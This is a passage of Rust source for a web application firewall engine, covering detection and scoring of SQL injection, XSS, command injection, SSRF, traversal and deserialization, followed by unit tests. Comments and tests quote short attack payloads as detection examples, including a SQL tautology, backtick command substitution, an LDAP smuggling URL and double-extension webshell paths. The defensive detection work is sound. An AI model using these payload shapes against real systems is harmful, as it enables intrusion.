                // URL-facing surfaces (query / cookie / headers) a bare
                // script URI stays critical: `?url=javascript:…` is a real
                // reflected-XSS shape. Same gate on every level — a
                // body-borne `javascript:` without tag context cannot
                // execute in any of the shapes it actually appears in. An
                // unclosed `<script` (search prose quoting the word) is
                // likewise zero value on every surface.
                let collected_js_uri = (pid == "XSS-007"
                    && value.source == ValueSource::Body
                    && !xss_script_uri_html_shaped(needle))
                    || (pid == "XSS-001"
                        && !xss_script_tag_shaped(
                            needle,
                            value.source != ValueSource::Body,
                        ));
                // A typed body field is never demoted by length: filler is
                // free, so "long enough" was a zero-cost bypass (2026-11-13
                // audit, P1). Only unstructured body blobs are weak.
                let weak = (is_meta_header && reflected_family)
                    || (value.source == ValueSource::Body
                        && !value.field
                        && reflected_family);
                // A bare "union select" without statement structure is a
                // search phrase: the needle and its libinjection twin
                // describe the same string, so neither scores — zero value,
                // mirrored across query/Referer/body or not. Level-
                // independent: `?bq=union select …` search phrases exist on
                // every tier and are not injections on any of them.
                let search_phrase = (matches!(pid, "SQL-001" | "SQL-002")
                    && !sqli_union_statement_shaped(needle))
                    || (matches!(pid, "SQL-008" | "SQL-009")
                        && !sqli_into_file_statement_shaped(needle))
                    || collected_js_uri;
                if weak {
                    severity = severity.min(2);
                    critical = false;
                } else if hit.category == AttackCategory::CrlfInjection
                    && ((value.source != ValueSource::Body
                        && crlf_header_injection_shaped(needle))
                        || injection_company)
                {
                    // `…\r\nX-Foo:` is response-splitting material on any
                    // surface except a body blob; bare multi-line text (a
                    // multi-line form input echoed into a query, prose) is
                    // not — CRLF-003/004 carry their own header shape at
                    // sev5 and stay critical via `severity >= 5` above.
                    // On strict, a same-value injection-family companion
                    // (command / traversal / SSRF / deser payload smuggled
                    // past the line break) restores the critical call that
                    // the blanket-body demotion gave up.
                    critical = true;
                } else if self.level.is_strict()
                    && value.source != ValueSource::Path
                    && matches!(
                        hit.category,
                        AttackCategory::CommandInjection
                            | AttackCategory::Deserialization
                    )
                {
                    // High-confidence injection families block outright at
                    // the Strict level instead of waiting for the scorer —
                    // but only off the path surface. Bare multi-line text
                    // in a body (`…\r\n` in log payloads) is far too common
                    // for a blanket CRLF escalation, and path matrix
                    // parameters (`/foo;cat=…`) are storage URL grammar,
                    // not a shell; the path-source hits also stay out of
                    // the RCE sub-score below.
                    critical = true;
                }
                if critical && !search_phrase && !monitored {
                    self.note_critical_hit(
                        hit.category,
                        monitored,
                        &mut critical_hit,
                    );
                }
                if !search_phrase {
                    if value.source == ValueSource::Path
                        && matches!(
                            hit.category,
                            AttackCategory::CommandInjection
                                | AttackCategory::Deserialization
                        )
                    {
                        // A command shape inside the path itself never
                        // reaches a shell — `;cat` is matrix-parameter
                        // grammar on storage URLs. The hit keeps its
                        // aggregate score but stays out of the RCE
                        // sub-score, or PINGWAF-1061 blocks benign
                        // storage-style paths at Strict.
                        self.scorer.add_severity_hit_ex(
                            &mut breakdown,
                            severity,
                            monitored,
                        );
                        recs.push(HitRec::Sig {
                            pattern: hit.pattern,
                            severity,
                            source: value.source.as_str(),
                            name: &value.name,
                            monitored,
                        });
                        surfaces.push(Surface::of(value.source));
                        continue;
                    }
                    self.scorer.add_category_hit_ex(
                        &mut breakdown,
                        hit.category,
                        severity,
                        monitored,
                    );
                    recs.push(HitRec::Sig {
                        pattern: hit.pattern,
                        severity,
                        source: value.source.as_str(),
                        name: &value.name,
                        monitored,
                    });
                    surfaces.push(Surface::of(value.source));
                }
            }

            // libinjection-style detectors on user-controlled values only.
            // Path/method/header-name are not attacker-typed strings the same
            // way query / body / cookie values are.
            if value.source == ValueSource::Path
                && path_tautology_segment(needle)
            {
                let monitored = self.hit_monitored(
                    AttackCategory::SqlInjection,
                    StackSet::GENERIC,
                );
                if !monitored {
                    self.note_critical_hit(
                        AttackCategory::SqlInjection,
                        monitored,
                        &mut critical_hit,
                    );
                }
                self.scorer.add_category_hit_ex(
                    &mut breakdown,
                    AttackCategory::SqlInjection,
                    5,
                    monitored,
                );
                recs.push(HitRec::Lib {
                    kind: "libinjection-sqli",
                    fingerprint: "path-segment-tautology".to_string(),
                    source: value.source.as_str(),
                    name: &value.name,
                    monitored,
                });
                surfaces.push(Surface::of(value.source));
            }
            // Raw backticks inside the path (`/ax--exec=`id`--remote`): URL
            // content never carries them unescaped, so a pair of them frames
            // a command substitution written by an attack tool.
            if value.source == ValueSource::Path
                && needle.matches('`').count() >= 2
            {
                let monitored = self.hit_monitored(
                    AttackCategory::CommandInjection,
                    StackSet::GENERIC,
                );
                if !monitored {
                    self.note_critical_hit(
                        AttackCategory::CommandInjection,
                        monitored,
                        &mut critical_hit,
                    );
                }
                self.scorer.add_category_hit_ex(
                    &mut breakdown,
                    AttackCategory::CommandInjection,
                    5,
                    monitored,
                );
                recs.push(HitRec::Lib {
                    kind: "ci-shape",
                    fingerprint: "path-backticks".to_string(),
                    source: value.source.as_str(),
                    name: &value.name,
                    monitored,
                });
                surfaces.push(Surface::of(value.source));
            }
            // Double executable extension at the path tail
            // (`/uploadfiles/apache.php.jpeg`): multi-extension parser abuse
            // prepping a webshell — the image suffix is camouflage.
            if value.source == ValueSource::Path
                && pt_double_exec_extension(&value.decoded)
            {
                let monitored = self.hit_monitored(
                    AttackCategory::PathTraversal,
                    StackSet::GENERIC,
                );
                if !monitored {
                    self.note_critical_hit(
                        AttackCategory::PathTraversal,
                        monitored,
                        &mut critical_hit,
                    );
                }
                self.scorer.add_category_hit_ex(
                    &mut breakdown,
                    AttackCategory::PathTraversal,
                    5,
                    monitored,
                );
                recs.push(HitRec::Lib {
                    kind: "pt-shape",
                    fingerprint: "double-exec-extension".to_string(),
                    source: value.source.as_str(),
                    name: &value.name,
                    monitored,
                });
                surfaces.push(Surface::of(value.source));
            }
            if !matches!(
                value.source,
                ValueSource::QueryParam
                    | ValueSource::Cookie
                    | ValueSource::Body
                    | ValueSource::Header
            ) {
                continue;
            }
            let (is_sqli, sqli_fp) = detect_sqli(needle);
            if is_sqli {
                let weak = is_meta_header
                    || (value.source == ValueSource::Body
                        && !value.field
                        && !value.text);
                // Same zero-score rule as the needle gate: a union-select
                // or into-file fingerprint without statement structure is
                // a search phrase, and the needle hit for it is skipped
                // as well. For tautology the discriminator is prose rather
                // than length: a long value that breaks a quote in front of
                // the operator, or carries SQL punctuation a sentence does
                // not use, is a probe however long it is. Length alone used
                // to decide, and padding `1' OR '1'='1` past 32 bytes — which
                // costs an attacker nothing — turned it into a "search
                // phrase" that scored zero. Long quote-keyword attacks carry
                // a UNION clause that has its own gate.
                let search_phrase = (sqli_fp.contains("union-select")
                    && !sqli_union_statement_shaped(needle))
                    || (sqli_fp.contains("into-file")
                        && !sqli_into_file_statement_shaped(needle))
                    || (sqli_fp.contains("tautology")
                        && needle.len() > 32
                        && !sqli_fp.contains("comment-terminator")
                        && !sqli_tautology_statement_shaped(needle)
                        && tautology_sits_in_prose(needle))
                    || (sqli_fp.contains("quote-keyword")
                        && needle.len() > 256);
                let (severity, critical) =
                    if weak { (2, false) } else { (5, true) };
                let monitored = self.hit_monitored(
                    AttackCategory::SqlInjection,
                    StackSet::GENERIC,
                );
                if critical && !search_phrase && !monitored {
                    self.note_critical_hit(
                        AttackCategory::SqlInjection,
                        monitored,
                        &mut critical_hit,
                    );
                }
                if !search_phrase {
                    self.scorer.add_category_hit_ex(
                        &mut breakdown,
                        AttackCategory::SqlInjection,
                        severity,
                        monitored,
                    );
                    recs.push(HitRec::Lib {
                        kind: "libinjection-sqli",
                        fingerprint: sqli_fp,
                        source: value.source.as_str(),
                        name: &value.name,
                        monitored,
                    });
                    surfaces.push(Surface::of(value.source));
                }
            }
            let (is_xss, xss_fp) = detect_xss(needle);
            if is_xss {
                // Mirrors the needle gate: a js-uri fingerprint on body
                // markup without tag structure is collected data — skipped
                // entirely, and the needle hit for it is skipped as well.
                // A script-tag fingerprint over an unclosed `<script` is
                // prose quoting the word.
                let collected_js_uri = (xss_fp.contains("js-uri")
                    && value.source == ValueSource::Body
                    && !xss_script_uri_html_shaped(needle))
                    || (xss_fp.contains("script-tag")
                        && !xss_script_tag_shaped(
                            needle,
                            value.source != ValueSource::Body,
                        ));
                let weak = is_meta_header
                    || (value.source == ValueSource::Body
                        && !value.field
                        && !value.text);
                let (severity, critical) =
                    if weak { (2, false) } else { (5, true) };
                let monitored =
                    self.hit_monitored(AttackCategory::Xss, StackSet::GENERIC);
                if critical && !collected_js_uri && !monitored {
                    self.note_critical_hit(
                        AttackCategory::Xss,
                        monitored,
                        &mut critical_hit,
                    );
                }
                if !collected_js_uri {
                    self.scorer.add_category_hit_ex(
                        &mut breakdown,
                        AttackCategory::Xss,
                        severity,
                        monitored,
                    );
                    recs.push(HitRec::Lib {
                        kind: "libinjection-xss",
                        fingerprint: xss_fp,
                        source: value.source.as_str(),
                        name: &value.name,
                        monitored,
                    });
                    surfaces.push(Surface::of(value.source));
                }
            }

            // Structural PHP-serialization / OGNL shapes: no single literal,
            // so they live beside the libinjection detectors. Weak signals
            // (meta headers, body blobs, oversized values) score instead of
            // blocking; Strict treats any such shape as a critical hit —
            // these shapes are only produced by serializers and expression
            // interpreters, which are exactly the surfaces being attacked.
            if let Some(shape) = detect_deser_shape(needle) {
                let weak = is_meta_header
                    || (value.source == ValueSource::Body
                        && !value.field
                        && !self.level.is_strict());
                let (severity, critical) = if weak {
                    (2, false)
                } else if self.level.is_strict() {
                    (5, true)
                } else {
                    (4, false)
                };
                let monitored = self.hit_monitored(
                    AttackCategory::Deserialization,
                    StackSet::GENERIC,
                );
                if critical && !monitored {
                    self.note_critical_hit(
                        AttackCategory::Deserialization,
                        monitored,
                        &mut critical_hit,
                    );
                }
                self.scorer.add_category_hit_ex(
                    &mut breakdown,
                    AttackCategory::Deserialization,
                    severity,
                    monitored,
                );
                recs.push(HitRec::Lib {
                    kind: "deser-shape",
                    fingerprint: shape.to_string(),
                    source: value.source.as_str(),
                    name: &value.name,
                    monitored,
                });
                surfaces.push(Surface::of(value.source));
            }

            // Exploit-only shape compositions, each a critical with no
            // honest counterpart: a shell command interleaved with an empty
            // backtick pair (`;wh``oami`), an SSRF-exploit scheme carrying a
            // framed newline (`ldap://…%0astats`), and a scheme prefix glued
            // to backslash traversal (`dir=http\..\admin\…`).
            if ci_backtick_interleaved(needle) {
                let monitored = self.hit_monitored(
                    AttackCategory::CommandInjection,
                    StackSet::GENERIC,
                );
                if !monitored {
                    self.note_critical_hit(
                        AttackCategory::CommandInjection,
                        monitored,
                        &mut critical_hit,
                    );
                }
                self.scorer.add_category_hit_ex(
                    &mut breakdown,
                    AttackCategory::CommandInjection,
                    5,
                    monitored,
                );
                recs.push(HitRec::Lib {
                    kind: "ci-shape",
                    fingerprint: "backtick-interleaved".to_string(),
                    source: value.source.as_str(),
                    name: &value.name,
                    monitored,
                });
                surfaces.push(Surface::of(value.source));
            }
            if ci_chr_chain(needle) {
                let monitored = self.hit_monitored(
                    AttackCategory::CommandInjection,
                    StackSet::GENERIC,
                );
                if !monitored {
                    self.note_critical_hit(
                        AttackCategory::CommandInjection,
                        monitored,
                        &mut critical_hit,
                    );
                }
                self.scorer.add_category_hit_ex(
                    &mut breakdown,
                    AttackCategory::CommandInjection,
                    5,
                    monitored,
                );
                recs.push(HitRec::Lib {
                    kind: "ci-shape",
                    fingerprint: "chr-codepoint-chain".to_string(),
                    source: value.source.as_str(),
                    name: &value.name,
                    monitored,
                });
                surfaces.push(Surface::of(value.source));
            }
            if ssrf_protocol_smuggling(needle) {
                let monitored =
                    self.hit_monitored(AttackCategory::Ssrf, StackSet::GENERIC);
                if !monitored {
                    self.note_critical_hit(
                        AttackCategory::Ssrf,
                        monitored,
                        &mut critical_hit,
                    );
                }
                self.scorer.add_category_hit_ex(
                    &mut breakdown,
                    AttackCategory::Ssrf,
                    5,
                    monitored,
                );
                recs.push(HitRec::Lib {
                    kind: "ssrf-shape",
                    fingerprint: "protocol-smuggling".to_string(),
                    source: value.source.as_str(),
                    name: &value.name,
                    monitored,
                });
                surfaces.push(Surface::of(value.source));
            }
            if pt_remote_backslash_include(needle) {
                let monitored = self.hit_monitored(
                    AttackCategory::PathTraversal,
                    StackSet::GENERIC,
                );
                if !monitored {
                    self.note_critical_hit(
                        AttackCategory::PathTraversal,
                        monitored,
                        &mut critical_hit,
                    );
                }
                self.scorer.add_category_hit_ex(
                    &mut breakdown,
                    AttackCategory::PathTraversal,
                    5,
                    monitored,
                );
                recs.push(HitRec::Lib {
                    kind: "pt-shape",
                    fingerprint: "remote-backslash-include".to_string(),
                    source: value.source.as_str(),
                    name: &value.name,
                    monitored,
                });
                surfaces.push(Surface::of(value.source));
            }

            // Strict level: structural EL / SSTI detection over the decoded
            // value. A container with interpreter-facing shape is treated as
            // a critical hit; Normal only scores template openers.
            if self.level.is_strict() {
                let expr_monitored = self.hit_monitored(
                    AttackCategory::TemplateInjection,
                    StackSet::GENERIC,
                );
                if let Some(container) = detect_expr_injection(needle) {
                    self.scorer.add_expr_hit_ex(&mut breakdown, expr_monitored);
                    if !expr_monitored {
                        self.note_critical_hit(
                            AttackCategory::TemplateInjection,
                            expr_monitored,
                            &mut critical_hit,
                        );
                    }
                    recs.push(HitRec::Expr {
                        container,
                        source: value.source.as_str(),
                        name: &value.name,
                        monitored: expr_monitored,
                    });
                    surfaces.push(Surface::of(value.source));
                } else if detect_js_call(needle)
                    && (value.field || value.source != ValueSource::Body)
                {
                    // A bracket-call in a real member field or on a
                    // URL-facing surface is structural attack material and
                    // scores into the RCE gate. The same shape inside an
                    // unstructured body blob (collected page text, log
                    // dumps) is prose — skipped entirely, like the
                    // search-phrase rule, or the RCE sub-score alone would
                    // re-block what the critical gate let through.
                    self.scorer.add_expr_hit_ex(&mut breakdown, expr_monitored);
                    if !expr_monitored {
                        self.note_critical_hit(
                            AttackCategory::TemplateInjection,
                            expr_monitored,
                            &mut critical_hit,
                        );
                    }
                    recs.push(HitRec::Expr {
                        container: "js-call",
                        source: value.source.as_str(),
                        name: &value.name,
                        monitored: expr_monitored,
                    });
                    surfaces.push(Surface::of(value.source));
                }
            }
        }

        // Also scan the normalized path itself — traversal patterns commonly
        // appear after `..` resolution rather than in raw query params.
        self.signatures
            .scan_into(&normalized.path, &mut hits, &mut seen);
        for hit in &hits {
            // Mirror of the decoded-value search-phrase gate: the path is a
            // reflected surface, so a compact or attribute `<script>` tag is
            // real attack material, while prose quoting the word
            // (`…binary<script is incorrect` as a URL slug) must not
            // one-shot through the sev-5 fast path. The gate also skips the
            // score: the family sub-score alone would re-block through
            // PINGWAF-1003 what the critical gate let through.
            let pid = self.signatures.pattern_id(hit.pattern);
            let search_phrase = pid == "XSS-001"
                && !xss_script_tag_shaped(&normalized.path, true);
            if search_phrase {
                continue;
            }
            let critical = (hit.severity >= 5)
                || (self.level.is_strict()
                    && hit.category == AttackCategory::CrlfInjection);
            let monitored = self.hit_monitored(
                hit.category,
                self.signatures.pattern(hit.pattern).stack,
            );
            if critical && !monitored {
                self.note_critical_hit(
                    hit.category,
                    monitored,
                    &mut critical_hit,
                );
            }
            // Mirror of the decoded-value gate: CI/Deser shapes found on the
            // resolved path keep their aggregate score but stay out of the
            // RCE sub-score.
            if matches!(
                hit.category,
                AttackCategory::CommandInjection
                    | AttackCategory::Deserialization
            ) {
                self.scorer.add_severity_hit_ex(
                    &mut breakdown,
                    hit.severity,
                    monitored,
                );
            } else {
                self.scorer.add_category_hit_ex(
                    &mut breakdown,
                    hit.category,
                    hit.severity,
                    monitored,
                );
            }
            recs.push(HitRec::Sig {
                pattern: hit.pattern,
                severity: hit.severity,
                source: "path",
                name: "",
                monitored,
            });
            surfaces.push(Surface::Path);
        }

        // ----- Build evaluation context (snapshot of Stage-1 scores) -----
        let parsed_ip = IpAddr::from_str(&request.client_ip).ok();
        let ssl = request.scheme.eq_ignore_ascii_case("https");
        let ctx = EvalContext {
            method: &normalized.method,
            path: &normalized.path,
            full_uri: &normalized.full_uri,
            host: normalized.host(),
            user_agent: normalized.user_agent(),
            body: normalized.body_str(),
            headers: normalized.headers,
            cookies: &normalized.cookies,
            client_ip: &request.client_ip,
            parsed_ip,
            country_code: request.country_code.as_deref(),
            ssl,
            waf_score: breakdown.total,
            waf_score_sqli: breakdown.sqli_score,
            waf_score_xss: breakdown.xss_score,
            waf_score_rce: breakdown.rce_score,
        };
        // Managed rules evaluate against the blocking-only snapshot: hits
        // downgraded to monitor-only can never push a family or aggregate
        // gate. The full snapshot stays available to custom rules (explicit
        // operator configuration) and the Allow pre-pass (allowlists must
        // not be blinded by monitor config).
        let block_ctx = EvalContext {
            waf_score: breakdown.block_total,
            waf_score_sqli: breakdown.block_sqli_score,
            waf_score_xss: breakdown.block_xss_score,
            waf_score_rce: breakdown.block_rce_score,
            ..ctx
        };

        // ----- Allow pre-pass -----
        // Allow rules are allowlist entries: they must win over both the
        // Stage-1 fast path and every other rule, otherwise an operator
        // could not exempt a health-check endpoint or an internal network.
        for rule in &self.rules {
            if !rule.enabled || rule.action != RuleAction::Allow {
                continue;
            }
            if rule.paranoia_level > paranoia
                || !self.stacks.contains(rule.stacks)
            {
                continue;
            }
            if !evaluate(&rule.expression, &ctx) {
                continue;
            }
            let mut matched = self.matched_from(&recs, &[]);
            matched.push(rule.id.to_string());
            return WafVerdict {
                action: WafAction::Pass,
                score: breakdown.total_u8(),
                matched_rules: matched,
                enforced_rule_id: None,
                details: format!(
                    "allow-rule matched: {} [{}]{}",
                    rule.id,
                    rule.name,
                    surfaces_marker(&surfaces)
                        .map_or_else(String::new, |marker| format!(
                            " {marker}"
                        )),
                ),
                breakdown,
            };
        }

        record_method(
            Method::WafSignature,
            stage1_started.elapsed().as_nanos() as u64,
        );

        if deadline_hit {
            append_inspection_note(&mut inspection_note, "request=deadline");
        }

        // ----- Fast-path Block on critical Stage-1 hit -----
        // `critical_hit` is only set for a hit that is neither
        // category/stack-monitored nor covered by a managed rule on the
        // per-rule monitor switch (see `note_critical_hit`), so a monitored
        // rule suppresses its own category without disabling the shortcut
        // for every other family.
        if self.fast_path_block_on_critical && critical_hit {
            let mut details = self.details_from(&recs, &[]);
            if let Some(note) = inspection_note.as_deref() {
                details.push(note.to_string());
            }
            return self.finalize_verdict(
                &mut breakdown,
                RuleHits {
                    matched: self.matched_from(&recs, &[]),
                    enforced: None,
                },
                details,
                Some(WafAction::Block),
                "stage1-critical",
                &surfaces,
            );
        }

        // ----- Stage 2: rule engine (non-Allow rules) -----
        let stage2_started = Instant::now();
        let mut rule_recs: Vec<RuleRec> = Vec::new();
        let mut forced_action: Option<WafAction> = None;
        // The rule that actually forces the verdict (L3-006): the first
        // enforcing (non-monitored) Block/Challenge rule that matched. Kept
        // apart from `matched_rules`, which is detection-ordered and often
        // starts with a detection signature.
        let mut enforced_block: Option<String> = None;
        let mut enforced_challenge: Option<String> = None;
        for rule in &self.rules {
            if !rule.enabled || rule.action == RuleAction::Allow {
                continue;
            }
            if rule.paranoia_level > paranoia
                || !self.stacks.contains(rule.stacks)
            {
                continue;
            }
            let is_managed = rule.id.starts_with("PINGWAF-");
            // Managed rules see the blocking-only score snapshot; custom
            // rules see the full aggregate.
            let rule_ctx = if is_managed { &block_ctx } else { &ctx };
            if !evaluate(&rule.expression, rule_ctx)
                || (rule.action == RuleAction::Block
                    && self.rule_exceptions.get(rule.id.as_ref()).is_some_and(
                        |scopes| {
                            scopes.iter().any(|scope| evaluate(scope, rule_ctx))
                        },
                    ))
            {
                continue;
            }
            let rule_monitored = self.rule_monitored(rule);
            rule_recs.push(RuleRec {
                id: &rule.id,
                name: &rule.name,
                action: rule.action,
                severity: rule.severity,
                monitored: rule_monitored,
            });
            match rule.action {
                RuleAction::Allow => {
                    unreachable!("allow rules handled in pre-pass")
                },
                RuleAction::Log => {
                    // The action is "record only": the hit stays visible in
                    // the aggregate score and event stream, but it must not
                    // push the blocking subset over the threshold. A single
                    // log rule used to be able to turn several stacked
                    // warnings into a 403.
                    self.scorer.add_severity_hit_ex(
                        &mut breakdown,
                        rule.severity,
                        true,
                    );
                },
                RuleAction::Block => {
                    self.scorer.add_severity_hit_ex(
                        &mut breakdown,
                        rule.severity,
                        rule_monitored,
                    );
                    if !rule_monitored {
                        forced_action = Some(WafAction::Block);
                        if enforced_block.is_none() {
                            enforced_block = Some(rule.id.to_string());
                        }
                    }
                },
                RuleAction::Challenge | RuleAction::JsChallenge => {
                    self.scorer.add_severity_hit_ex(
                        &mut breakdown,
                        rule.severity,
                        rule_monitored,
                    );
                    if !rule_monitored
                        && forced_action != Some(WafAction::Block)
                    {
                        forced_action = Some(WafAction::Challenge);
                        if enforced_challenge.is_none() {
                            enforced_challenge = Some(rule.id.to_string());
                        }
                    }
                },
            }
        }

        record_method(
            Method::WafExpression,
            stage2_started.elapsed().as_nanos() as u64,
        );

        let with_crs = |verdict: WafVerdict| {
            let Some((rules, enforce)) = crs else {
                return verdict;
            };
            let body =
                if request.headers.iter().any(|(name, _)| {
                    name.eq_ignore_ascii_case("content-encoding")
                }) {
                    normalized.body_text.as_deref().map(str::as_bytes)
                } else {
                    request.body.as_deref()
                };
            rules.apply(
                request,
                body,
                enforce && self.mode == WafMode::Block,
                verdict,
            )
        };
        // ----- Final scoring -----
        breakdown.overall_class = self.scorer.classify(breakdown.block_total);
        let action = if let Some(a) = forced_action {
            a
        } else if self.scorer.should_block(breakdown.block_total) {
            WafAction::Block
        } else if breakdown.total > 0 {
            // Below threshold but something fired — surface it as Monitor so
            // the caller still logs the event. Monitor-only hits keep their
            // aggregate score, so a downgrade surfaces here exactly as an
            // ordinary sub-threshold detection does.
            WafAction::Monitor
        } else {
            WafAction::Pass
        };

        // A clean pass never materializes hit strings — zero formatting
        // cost on the happy path. `Pass` can only be reached when nothing
        // fired anywhere (any hit or Log rule would have raised the score).
        if action == WafAction::Pass {
            debug_assert!(recs.is_empty() && rule_recs.is_empty());
            let mut verdict = WafVerdict::pass();
            // A clean verdict must still carry the fact that the body was
            // only partly inspected; otherwise a blind spot is indistinguish-
            // able from a genuinely clean request.
            if let Some(note) = inspection_note.as_deref() {
                verdict.details = note.to_string();
            }
            return with_crs(verdict);
        }

        let reason = match breakdown.overall_class {
            ScoreClass::Clean => "clean",
            ScoreClass::LikelyClean => "likely-clean",
            ScoreClass::LikelyAttack => "likely-attack",
            ScoreClass::Attack => "attack",
        };
        let enforced = match forced_action {
            Some(WafAction::Block) => enforced_block,
            Some(WafAction::Challenge) => enforced_challenge,
            _ => None,
        };
        let mut details = self.details_from(&recs, &rule_recs);
        if let Some(note) = inspection_note.as_deref() {
            details.push(note.to_string());
        }
        with_crs(self.finalize_verdict(
            &mut breakdown,
            RuleHits {
                matched: self.matched_from(&recs, &rule_recs),
                enforced,
            },
            details,
            Some(action),
            reason,
            &surfaces,
        ))
    }

    /// Rule identifiers for every recorded hit, in first-seen order.
    fn matched_from(
        &self,
        recs: &[HitRec<'_>],
        rules: &[RuleRec<'_>],
    ) -> Vec<String> {
        let mut matched = Vec::with_capacity(recs.len() + rules.len());
        for rec in recs {
            match rec {
                HitRec::Sig { pattern, .. } => matched
                    .push(self.signatures.pattern_id(*pattern).to_string()),
                HitRec::Lib { kind, .. } => matched.push(kind.to_string()),
                HitRec::Expr { .. } => matched.push("EXPR-INJ".to_string()),
            }
        }
        for rule in rules {
            matched.push(rule.id.to_string());
        }
        matched
    }

    /// Human-readable explanation for every recorded hit.
    fn details_from(
        &self,
        recs: &[HitRec<'_>],
        rules: &[RuleRec<'_>],
    ) -> Vec<String> {
        let mut details = Vec::with_capacity(recs.len() + rules.len());
        for rec in recs {
            let monitored_suffix = match rec {
                HitRec::Sig { monitored, .. }
                | HitRec::Lib { monitored, .. }
                | HitRec::Expr { monitored, .. } => {
                    if *monitored {
                        " [monitored]"
                    } else {
                        ""
                    }
                },
            };
            match rec {
                HitRec::Sig {
                    pattern,
                    severity,
                    source,
                    name,
                    ..
                } => {
                    let p = self.signatures.pattern(*pattern);
                    details.push(format!(
                        "{} [{} sev={}] in {} '{}'{}",
                        p.id,
                        p.category,
                        severity,
                        source,
                        detail_text(name),
                        monitored_suffix
                    ));
                },
                HitRec::Lib {
                    kind,
                    fingerprint,
                    source,
                    name,
                    ..
                } => {
                    details.push(format!(
                        "{} [{}] in {} '{}'{}",
                        kind,
                        fingerprint,
                        source,
                        detail_text(name),
                        monitored_suffix
                    ));
                },
                HitRec::Expr {
                    container,
                    source,
                    name,
                    ..
                } => {
                    details.push(format!(
                        "expr-injection [{}] in {} '{}'{}",
                        container,
                        source,
                        detail_text(name),
                        monitored_suffix
                    ));
                },
            }
        }
        for rule in rules {
            let suffix = if rule.monitored { " [monitored]" } else { "" };
            // `rule_action` is the action the rule was *configured* with — it
            // stays `block` even when the site mode (or the per-rule monitor
            // switch) suppressed enforcement. Naming it here instead of a bare
            // `action` keeps the original rule action in the event payload.
            details.push(format!(
                "{} [{}] rule_action={} sev={}{}",
                rule.id,
                detail_text(rule.name),
                rule.action.as_str(),
                rule.severity,
                suffix
            ));
        }
        details
    }

    fn finalize_verdict(
        &self,
        breakdown: &mut ScoreBreakdown,
        rules: RuleHits,
        details: Vec<String>,
        action: Option<WafAction>,
        reason: &str,
        surfaces: &[Surface],
    ) -> WafVerdict {
        breakdown.overall_class = self.scorer.classify(breakdown.block_total);
        let requested = action.unwrap_or(WafAction::Pass);
        let mut action = requested;
        // Site-wide observe-only mode: the verdict becomes `Monitor` and the
        // request goes through. That part is the documented semantics — what
        // must not happen is the *downgrade disappearing*: an event that only
        // says `action: monitor` is indistinguishable from a rule configured to
        // log, so an operator reading the dashboard concludes the block rule is
        // broken. The event struct has no dedicated field, so the marker rides
        // in `details` (the field the data plane ships as `waf_details`).
        let downgraded = if self.mode == WafMode::Monitor
            && matches!(requested, WafAction::Block | WafAction::Challenge)
        {
            action = WafAction::Monitor;
            Some(enforce_action_str(requested))
        } else {
            None
        };
        // De-dup matched ids while preserving first-seen order.
        let mut seen: Vec<String> = Vec::with_capacity(rules.matched.len());
        for id in rules.matched {
            if !seen.contains(&id) {
                seen.push(id);
            }
        }
        let mut detail_str = if details.is_empty() {
            reason.to_string()
        } else {
            format!("{}: {}", reason, details.join("; "))
        };
        // Where the request was hit (D17): `surface=` names the first hit
        // surface in reading order and `surfaces=` lists every distinct one,
        // so an event is no longer a single blob of mixed body/query/header
        // hits. Emitted before the downgrade phrase (which stays the trailing,
        // documented marker) and omitted when nothing was recorded — so every
        // existing detail shape keeps its documented parts. The values are
        // fixed vocabulary words, never request content or rule internals, so
        // the marker cannot leak data or rule details.
        if let Some(first) = first_surface(surfaces) {
            detail_str.push_str(&format!("; surface={}", first.as_str()));
        }
        if let Some(marker) = surfaces_marker(surfaces) {
            let names = marker.trim_start_matches('[').trim_end_matches(']');
            detail_str.push_str(&format!("; surfaces={names}"));
        }
        if let Some(enforced) = downgraded {
            detail_str.push_str(&format!(
                "; downgraded=true would_enforce={enforced} \
                 cause=site-mode-monitor"
            ));
        }
        WafVerdict {
            action,
            score: breakdown.total_u8(),
            matched_rules: seen,
            enforced_rule_id: if matches!(action, WafAction::Monitor) {
                // Nothing was enforced.
                None
            } else {
                rules.enforced
            },
            details: detail_str,
            breakdown: *breakdown,
        }
    }

    /// Expose the normalized view of a request — handy for tests and for
    /// upstream code that wants to log what the WAF actually saw.
    pub fn normalize<'a>(
        &self,
        request: &'a RequestData,
    ) -> NormalizedRequest<'a> {
        normalize_request_with_host(
            &request.method,
            &request.path,
            &request.query,
            &request.headers,
            request.body.as_deref(),
            self.max_decode_layers,
            self.level.is_strict(),
            (!request.host.is_empty()).then_some(request.host.as_str()),
        )
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::normalize::normalize_request;

    fn engine() -> WafEngine {
        // No wall-clock deadline in unit tests: the production default is a
        // safety valve, and a slow CI host must not turn a verdict test into a
        // timing test.
        WafEngine::new(&WafEngineConfig {
            inspection_deadline: Duration::ZERO,
            ..WafEngineConfig::default()
        })
    }

    fn req(method: &str, path: &str, query: &str) -> RequestData {
        RequestData {
            method: method.into(),
            path: path.into(),
            query: query.into(),
            headers: vec![
                ("User-Agent".into(), "Mozilla/5.0".into()),
                ("Host".into(), "example.com".into()),
            ],
            host: "example.com".into(),
            body: None,
            client_ip: "203.0.113.10".into(),
            country_code: Some("US".into()),
            scheme: "https".into(),
            protocol: "HTTP/1.1".into(),
        }
    }

    #[test]
    fn small_bodies_reserve_kib_not_a_mib() {
        let mut request = req("POST", "/login", "");
        request.body = Some(bytes::Bytes::from(vec![b'a'; 1024]));
        let estimate = estimated_scan_bytes(&request);
        assert!(
            estimate < 1024 * 1024,
            "a small body must not reserve a 1 MiB floor: {estimate}"
        );
    }

    #[test]
    fn exhausted_budget_skips_the_body_instead_of_blocking() {
        let engine = engine();
        let mut request = req("POST", "/login", "");
        request.body =
            Some(bytes::Bytes::from(b"username=1' OR '1'='1".to_vec()));
        let verdict = engine.inspect_without_body(&request, None);
        assert_ne!(
            verdict.action,
            WafAction::Block,
            "budget exhaustion must not fail closed: {}",
            verdict.details
        );
        assert!(
            verdict
                .matched_rules
                .iter()
                .any(|rule| rule == "scan_budget_body_skipped"),
            "the skipped body must be visible in the verdict: {}",
            verdict.details
        );
        assert!(verdict.details.contains("scan budget exhausted"));
    }

    #[test]
    fn undecodable_body_encoding_is_visible_in_a_clean_verdict() {
        let engine = engine();
        let mut request = req("POST", "/api/login", "");
        request
            .headers
            .push(("Content-Encoding".into(), "br".into()));
        request.body = Some(bytes::Bytes::from(b"abc".to_vec()));
        let verdict = engine.inspect(&request);
        assert_eq!(verdict.action, WafAction::Pass);
        assert!(
            verdict.details.contains("body=uninspected"),
            "a clean pass must still say the body was not inspected: {}",
            verdict.details
        );
    }

    #[test]
